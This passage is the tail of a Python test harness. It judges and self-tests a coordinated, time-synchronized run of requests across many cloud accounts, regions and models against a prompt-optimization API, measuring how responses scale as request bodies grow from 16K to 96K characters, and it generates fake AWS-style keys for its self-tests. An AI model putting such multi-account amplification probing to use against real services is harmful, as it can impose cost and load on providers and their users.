        amp_ok = (T[top]["cpr_ratio_vs_16K"] or 0) >= 0.8
        cps_ok = (T[top]["cps_ratio_vs_16K"] or 0) >= 0.8
        tail_ok = T[top]["tail_ok_rate"] >= 90.0
        reason.append("top=%s rate200=%.1f cpr_ratio=%s cps_ratio=%s tail=%.1f" %
                      (TIER_LABEL[top], T[top]["rate200"], T[top]["cpr_ratio_vs_16K"],
                       T[top]["cps_ratio_vs_16K"], T[top]["tail_ok_rate"]))
        if top == TIERS[-1] and amp_ok and cps_ok and tail_ok:
            verdict = "BODYAMP2_LINEAR"
        elif (not amp_ok) or (not tail_ok) or (not cps_ok):
            verdict = "BODYAMP2_SATURATED"
        else:
            verdict = "BODYAMP2_MIXED_%dK" % (top // 1000)
    detail = {
        "verdict": verdict, "reason": reason,
        "sts_ok": sts_ok, "gate_hits": gate_hits, "s1_rows": len(s1),
        "primary": len(prim), "ok200": len(okall), "netfail": netfail,
        "top_ok": top, "level_wall_s": LEVEL_WALL_S, "cap": CAP,
        "tiers": {TIER_LABEL[t]: T[t] for t in TIERS},
        "model_breakdown": MB, "region_breakdown": RB,
        "done": done[-1] if done else None,
    }
    return verdict, detail


def phase_sum():
    rows = read_rows("fires_s0.jsonl") + read_rows("fires_s1.jsonl") + read_rows("markers_fire.jsonl")
    markers = read_rows("markers_s1.jsonl")
    verdict, detail = judge_from_rows(rows, markers)
    final = {"tag": TAG, "intent": INTENT, "verdict": verdict, "detail": detail,
             "t0": T0_UTC, "tiers": TIERS, "config": {
                 "target_accounts": TARGET_ACCTS, "lanes": LANES_EXPECTED, "cap": CAP,
                 "wall_s": WALL_S, "level_wall_s": LEVEL_WALL_S, "fire_hard_s": FIRE_HARD_S,
                 "regions": REGIONS, "models": MODELS},
             "out_dir": OUT_DIR, "ts": iso()}
    with open(os.path.join(OUT_DIR, "FINAL.json"), "w", encoding="utf-8") as f:
        json.dump(final, f, ensure_ascii=False, indent=1)
    emit("markers_fire.jsonl", {"stage": "SUM_DONE", "verdict": verdict, "ts": iso()})
    print(json.dumps({"verdict": verdict, "detail": detail}, ensure_ascii=False)[:4000])
    return final

# ---------------------------------------------------------------- selftests


def parse_selftest():
    r1 = {"optimizedPrompt": {"Events": [
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": "HELLO"}}}},
        {"optimizedPromptEvent": {"optimizedPrompt": {"textPrompt": {"text": " WORLD"}}}}]}}
    t1 = parse_op_stream(r1)
    via1, ev1 = PARSE_DIAG.get("via"), PARSE_DIAG.get("n_events")
    r2 = {"optimizedPrompt": [{"foo": "ZZZ"}, {"bar": {"baz": "YYY"}}]}
    t2 = parse_op_stream(r2)
    via2 = PARSE_DIAG.get("via")
    r3 = {"optimizedPrompt": [{"internalServerException": {"message": "boom"}}]}
    t3 = parse_op_stream(r3)
    ok = (t1 == "HELLO WORLD" and via1 == "model_chain" and ev1 == 2 and t2 == "ZZZYYY"
          and via2 == "fallback" and t3 == "")
    return {"ok": ok, "t1": t1[:40], "t2": t2[:40], "t3": t3[:40], "via1": via1, "via2": via2}


def _synth(rate_map=None, chars_map=None, tail_map=None, netfail_all=False, n_acct=10):
    rate_map = rate_map or {}
    chars_map = chars_map or {}
    tail_map = tail_map or {}
    NREQ = {16000: 20, 24000: 14, 32000: 10, 40000: 8, 64000: 5, 96000: 3}
    rows = []
    for i in range(n_acct):
        acct = "%012d" % (400000000000 + i)
        a = sha12(acct)
        rows.append({"stage": "S0", "acct_sha12": a, "status": 200, "account_match": True})
        for t in TIERS:
            nreq = NREQ[t]
            nok = int(round(nreq * rate_map.get(t, 1.0)))
            for j in range(nreq):
                ep = 1000.0 + j * (200.0 / nreq)
                if netfail_all:
                    row = {"stage": "S1", "acct_sha12": a, "tier": t, "status": 0,
                           "code": "ConnectTimeoutError", "err": "connect timed out",
                           "chars": 0, "retry_n": 0, "ep": ep, "lat": 1.0}
                elif j < nok:
                    ch = chars_map.get(t, int(t * 1.03))
                    row = {"stage": "S1", "acct_sha12": a, "tier": t, "status": 200,
                           "code": "", "err": "", "chars": ch, "retry_n": 0, "ep": ep, "lat": 1.0,
                           "head_ok": True, "tail_ok": tail_map.get(t, True)}
                else:
                    row = {"stage": "S1", "acct_sha12": a, "tier": t, "status": 400,
                           "code": "ValidationException", "err": "input is too long",
                           "chars": 0, "retry_n": 0, "ep": ep, "lat": 1.0}
                rows.append(row)
    return rows


def judge_selftest():
    cases = []
    v, _ = judge_from_rows(_synth(), [{"stage": "BODYAMP2_DONE", "lanes": 60}])
    cases.append(("LINEAR", v, "BODYAMP2_LINEAR"))
    v, _ = judge_from_rows(_synth(chars_map={64000: 32000, 96000: 32000},
                                  tail_map={64000: False, 96000: False}),
                           [{"stage": "BODYAMP2_DONE", "lanes": 60}])
    cases.append(("SATURATED", v, "BODYAMP2_SATURATED"))
    v, _ = judge_from_rows(_synth(rate_map={24000: 0.0}), [{"stage": "BODYAMP2_DONE", "lanes": 60}])
    cases.append(("REJECTED", v, "BODYAMP2_REJECTED"))
    v, _ = judge_from_rows(_synth(rate_map={96000: 0.0}), [{"stage": "BODYAMP2_DONE", "lanes": 60}])
    cases.append(("MIXED_64", v, "BODYAMP2_MIXED_64K"))
    v, _ = judge_from_rows([], [])
    cases.append(("BLOCKED", v, "BLOCKED"))
    v, _ = judge_from_rows(_synth(netfail_all=True), [{"stage": "BODYAMP2_DONE", "lanes": 60}])
    cases.append(("PARTIAL", v, "PARTIAL"))
    v, _ = judge_from_rows(_synth(rate_map={32000: 0.0, 40000: 0.0, 64000: 0.0, 96000: 0.0}), [{"stage": "BODYAMP2_DONE", "lanes": 60}])
    cases.append(("MIXED_24", v, "BODYAMP2_MIXED_24K"))
    return {"cases": [{"name": n, "got": g, "want": w, "ok": g == w} for n, g, w in cases],
            "ok": all(g == w for _, g, w in cases)}

# ---------------------------------------------------------------- firepath selftest


def _fake_creds(n=10):
    out = []
    for i in range(n):
        acct = "%012d" % (400000000000 + i)
        ak = "AKIA" + hashlib.md5(("bodyamp-fake-%d" % i).encode()).hexdigest()[:16].upper()
        sk = (hashlib.sha256(("bodyamp-sk-%d" % i).encode()).hexdigest() * 2)[:40]
        out.append({"acct": acct, "ak": ak, "sk": sk,
                    "ak_sha12": sha12(ak), "sk_sha12": sha12(sk), "acct_sha12": sha12(acct)})
    return out


def firepath_selftest():
    import shutil
    g = globals()
    old = {k: g[k] for k in ("OUT_DIR", "SYNC_T0", "LEVEL_WALL_S", "CAP", "TARGET_ACCTS")}
    old_trunc = _FAKE_TRUNC_TIER[0]
    old_env = os.environ.get(SECRET_ENV)
    tmp1 = os.path.join(os.path.dirname(os.path.abspath(__file__)), "_firepath_tmp1")
    tmp2 = os.path.join(os.path.dirname(os.path.abspath(__file__)), "_firepath_tmp2")
    res = {"ok": False}
    try:
        for d in (tmp1, tmp2):
            if os.path.isdir(d):
                shutil.rmtree(d)
            os.makedirs(d)
        fake_t0 = int(now()) - 2
        creds = _fake_creds(10)
        _FAKE_MODE[0] = True
        _FAKE_TRUNC_TIER[0] = None
        g["OUT_DIR"] = tmp1
        g["SYNC_T0"] = fake_t0
        g["LEVEL_WALL_S"] = 4
        g["CAP"] = 400
        os.environ[SECRET_ENV] = json.dumps({"t0": fake_t0, "creds": creds})
        r1 = phase_fire()
        rows = read_rows("fires_s1.jsonl")
        mk = read_rows("markers_s1.jsonl")
        lanes = {r.get("lane") for r in rows}
        sizes_ok = all(int(r.get("prompt_len") or 0) == int(r.get("tier")) and
                       r.get("body_tier") == TIER_LABEL[int(r.get("tier"))] for r in rows)
        nonce_ok = all(r.get("head_ok") and r.get("tail_ok") for r in rows)
        model_ok = all(r.get("model") in MODELS for r in rows)
        region_ok = all(r.get("region") in REGIONS for r in rows)
        done1 = [m for m in mk if m.get("stage") == "BODYAMP2_DONE"]
        base_ok = (r1.get("fired") and r1.get("alive") == 10 and r1.get("lanes") == 60
                   and len(rows) > 0 and len(lanes) >= 55 and len(lanes) <= 60
                   and sizes_ok and nonce_ok and model_ok and region_ok and len(done1) == 1)
        # ---- negative control: tail truncation at 96K must be detected
        g["OUT_DIR"] = tmp2
        g["LEVEL_WALL_S"] = 3
        g["CAP"] = 150
        _FAKE_TRUNC_TIER[0] = 96000
        r2 = phase_fire()
        rows2 = read_rows("fires_s1.jsonl")
        mk2 = read_rows("markers_s1.jsonl")
        r96 = [x for x in rows2 if x.get("tier") == 96000 and _num0(x.get("status")) == 200]
        trunc_detected = len(r96) > 0 and all(not x.get("tail_ok") for x in r96)
        v2, _ = judge_from_rows(rows2 + read_rows("fires_s0.jsonl"), mk2)
        res = {"ok": bool(base_ok and trunc_detected and v2 == "BODYAMP2_SATURATED"),
               "base_ok": base_ok, "r1": r1, "rows1": len(rows), "lanes1": len(lanes),
               "sizes_ok": sizes_ok, "nonce_ok": nonce_ok, "model_ok": model_ok,
               "region_ok": region_ok, "trunc_detected": trunc_detected, "trunc_verdict": v2,
               "r2": r2, "rows2": len(rows2)}
    except Exception as e:  # noqa: BLE001
        res = {"ok": False, "exc": "%s:%s" % (type(e).__name__, str(e)[:300]),
               "tb": traceback.format_exc()[-800:]}
    finally:
        _FAKE_MODE[0] = False
        _FAKE_TRUNC_TIER[0] = old_trunc
        for k, v in old.items():
            g[k] = v
        if old_env is None:
            os.environ.pop(SECRET_ENV, None)
        else:
            os.environ[SECRET_ENV] = old_env
        for d in (tmp1, tmp2):
            try:
                shutil.rmtree(d)
            except Exception:
                pass
    return res



def earlyguard_selftest():
    """Static regression for the fact#764701 EARLY-guard device defect.

    A) gate-level: now=T0-19 -> entered=fire with zero sleep (the old guard
       aborted exactly here: now < T0-5 while the wait chain ends at T0-20).
    B) gate-level: now=T0-61 -> entered=sleep, sleeps min(300, T0-now-WAIT_LEAD)
       = 41s, then ok to fire.
    C) phase-level replay of the live failure shape: phase_fire at now=T0-19
       under fake mode -> fired=True and zero FIRE_ABORT/EARLY markers.
    """
    import shutil
    g = globals()
    old = {k: g[k] for k in ("OUT_DIR", "SYNC_T0", "LEVEL_WALL_S", "CAP")}
    old_env = os.environ.get(SECRET_ENV)
    old_lead = os.environ.get("WAIT_LEAD")
    old_mode = _FAKE_MODE[0]
    old_trunc = _FAKE_TRUNC_TIER[0]
    tmp = os.path.join(os.path.dirname(os.path.abspath(__file__)), "_earlyguard_tmp")
    res = {"ok": False, "cases": []}
    try:
        if os.path.isdir(tmp):
            shutil.rmtree(tmp)
        os.makedirs(tmp)
        T0 = 1796457600
        os.environ["WAIT_LEAD"] = "20"
        g["SYNC_T0"] = T0
        # A: now = T0-19 -> immediate fire, zero sleep
        clock = [T0 - 19.0]
        slept = []

        def nowA():
            return clock[0]

        def sleepA(c):
            slept.append(c)
            clock[0] += c
        gateA = prefire_gate(nowf=nowA, sleepf=sleepA)
        okA = gateA["entered"] == "fire" and gateA["ok"] and not slept
        res["cases"].append({"name": "gate@T0-19s", "ok": bool(okA),
                             "entered": gateA["entered"], "slept": slept[:3]})
        # B: now = T0-61 -> dynamic sleep 41s then fire
        clock = [T0 - 61.0]
        slept = []

        def nowB():
            return clock[0]

        def sleepB(c):
            slept.append(c)
            clock[0] += c
        gateB = prefire_gate(nowf=nowB, sleepf=sleepB)
        okB = (gateB["entered"] == "sleep" and gateB["ok"] and len(slept) == 1
               and abs(slept[0] - 41.0) < 0.01 and clock[0] >= T0 - 20)
        res["cases"].append({"name": "gate@T0-61s", "ok": bool(okB),
                             "entered": gateB["entered"],
                             "slept": [round(x, 1) for x in slept[:3]],
                             "clock_off_t0": round(clock[0] - T0, 1)})
        # C: phase_fire replay at now=T0-19 (live failure shape of run 47450811588)
        g["OUT_DIR"] = tmp
        g["SYNC_T0"] = int(now()) + 19
        g["LEVEL_WALL_S"] = 2
        g["CAP"] = 60
        _FAKE_MODE[0] = True
        _FAKE_TRUNC_TIER[0] = None
        os.environ[SECRET_ENV] = json.dumps({"t0": g["SYNC_T0"], "creds": _fake_creds(10)})
        rC = phase_fire()
        mk = read_rows("markers_fire.jsonl")
        aborts = [m for m in mk if m.get("stage") == "FIRE_ABORT" and m.get("reason") == "EARLY"]
        rows = read_rows("fires_s1.jsonl")
        okC = bool(rC.get("fired")) and not aborts and len(rows) > 0
        res["cases"].append({"name": "phase_fire@T0-19s", "ok": bool(okC),
                             "fired": rC.get("fired"), "early_aborts": len(aborts),
                             "rows": len(rows)})
        res["ok"] = bool(okA and okB and okC)
    except Exception as e:  # noqa: BLE001
        res = {"ok": False, "exc": "%s:%s" % (type(e).__name__, str(e)[:300]),
               "tb": traceback.format_exc()[-800:]}
    finally:
        _FAKE_MODE[0] = old_mode
        _FAKE_TRUNC_TIER[0] = old_trunc
        for k, v in old.items():
            g[k] = v
        if old_lead is None:
            os.environ.pop("WAIT_LEAD", None)
        else:
            os.environ["WAIT_LEAD"] = old_lead
        if old_env is None:
            os.environ.pop(SECRET_ENV, None)
        else:
            os.environ[SECRET_ENV] = old_env
        try:
            shutil.rmtree(tmp)
        except Exception:
            pass
    return res


def phase_wait():
    lead = int(os.environ.get("WAIT_LEAD", "20"))
    target = SYNC_T0 - lead
    rem = target - now()
    if rem <= 0:
        print(json.dumps({"wait": "done", "now": iso(), "target": iso(target)}))
        return
    chunk = min(540.0, rem)
    time.sleep(max(0.0, chunk))
    print(json.dumps({"wait": "slept", "slept": round(chunk, 1), "now": iso(),
                      "remaining": round(target - now(), 1)}))


# ---------------------------------------------------------------- main

def main():
    cmd = sys.argv[1] if len(sys.argv) > 1 else "selftest"
    os.makedirs(OUT_DIR, exist_ok=True)
    if cmd == "wait":
        phase_wait()
        return
    if cmd == "preflight":
        r = phase_preflight()
        print(json.dumps(r, ensure_ascii=False)[:3000])
        sys.exit(0 if r.get("ok") else 2)
    if cmd == "fire":
        r = phase_fire()
        print(json.dumps(r, ensure_ascii=False))
        sys.exit(0 if r.get("fired") else 2)
    if cmd == "sum":
        f = phase_sum()
        sys.exit(0 if f.get("verdict") else 2)
    if cmd == "judgeselftest":
        r = judge_selftest()
        print(json.dumps(r, ensure_ascii=False))
        sys.exit(0 if r.get("ok") else 2)
    if cmd == "firepathselftest":
        r = firepath_selftest()
        print(json.dumps(r, ensure_ascii=False)[:3000])
        sys.exit(0 if r.get("ok") else 2)
    if cmd == "earlyguardselftest":
        r = earlyguard_selftest()
        print(json.dumps(r, ensure_ascii=False)[:3000])
        sys.exit(0 if r.get("ok") else 2)
    if cmd == "parseselftest":
        r = parse_selftest()
        print(json.dumps(r, ensure_ascii=False))
        sys.exit(0 if r.get("ok") else 2)
    if cmd == "selftest":
        r1 = parse_selftest()
        r2 = judge_selftest()
        r3 = firepath_selftest()
        r4 = earlyguard_selftest()
        out = {"parse": r1, "judge": r2, "firepath_ok": r3.get("ok"),
               "firepath": {k: r3.get(k) for k in ("base_ok", "lanes1", "rows1", "trunc_detected",
                                                    "trunc_verdict", "exc")},
               "earlyguard": r4,
               "ok": bool(r1.get("ok") and r2.get("ok") and r3.get("ok") and r4.get("ok"))}
        print(json.dumps(out, ensure_ascii=False)[:4000])
        sys.exit(0 if out["ok"] else 2)
    print("usage: runner_bodyamp2_764720.py [wait|preflight|fire|sum|selftest|parseselftest|judgeselftest|firepathselftest|earlyguardselftest]")
    sys.exit(1)


if __name__ == "__main__":
    main()
